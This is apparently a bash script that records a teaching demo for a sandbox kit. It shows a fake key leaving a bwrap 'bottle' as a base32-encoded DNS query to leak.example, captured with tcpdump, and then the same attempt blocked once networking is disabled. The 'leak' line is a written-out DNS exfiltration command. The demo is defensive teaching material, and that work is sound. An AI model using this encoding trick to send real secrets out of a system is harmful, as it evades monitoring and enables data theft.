#!/usr/bin/env bash
# SPDX-License-Identifier: AGPL-3.0-or-later
# Fallback recording, module 5: a fake secret leaves the bottle in a DNS query name.
# Then the fix: no network in the bottle (bottle.sh --step 5).
# Needs: bwrap, dig, tcpdump, and sudo for tcpdump only.
# Record it in a container or a VM, so that tcpdump shows no address of your own network.
# Uses /tmp/demo-lab only. The name is under .example (reserved), so no one can own it.
set -euo pipefail

# trash-cli is not installed everywhere. Only the fixed demo path above is removed.
# git objects are read-only: chmod first, or rm asks about each file.
remove() { if command -v trash >/dev/null; then trash -- "$@"; else chmod -R u+w -- "$@" && rm -r -- "$@"; fi; }

kit=${KIT:-$(cd "$(dirname "$0")/.." && pwd)}
lab=/tmp/demo-lab

show() {
    printf '\n\033[1m$ %s\033[0m\n' "$1"
    sleep 1
    eval "$1" || true
    sleep 2
}
say() {
    printf '\n\033[33m# %s\033[0m\n' "$*"
    sleep 1.5
}

[[ -e $lab ]] && remove "$lab"
"$kit/make-lab.sh" "$lab" >/dev/null
cd "$lab"
export PATH="$kit:$PATH"
# shellcheck disable=SC2016 # the command substitution must run in the bottle
leak='dig +short +tries=1 +time=2 $(base32 -w0 < fake.key | tr -d =).leak.example'

# Print only interface, direction and query name of the demo queries: no addresses on the
# projector, and no other DNS traffic of the machine.
# shellcheck disable=SC2016 # awk fields, not shell variables
watch='sudo tcpdump -nli any port 53 2>/dev/null | awk '"'"'/leak/ {print $2, $3, $(NF-1); fflush()}'"'"' &'

# Ask for the sudo password now, in the foreground: a background job cannot read it.
sudo -v

say "host: watch DNS on port 53 (interface, direction, name only)"
show "$watch"
sleep 1 # tcpdump needs a moment before it captures
say "bottle, step 4 (network on): encode the fake key as a host name"
show "bottle.sh --step 4 -- sh -c '$leak'"
say "tcpdump shows the fake secret in the query name. no HTTP request was necessary"
say "the fix: no network in the bottle (step 5). a resolver outside refuses unknown names"
show "bottle.sh --step 5 -- sh -c '$leak'"
say "the bottle cannot send the query: no new leak.example line"
sudo pkill tcpdump || true
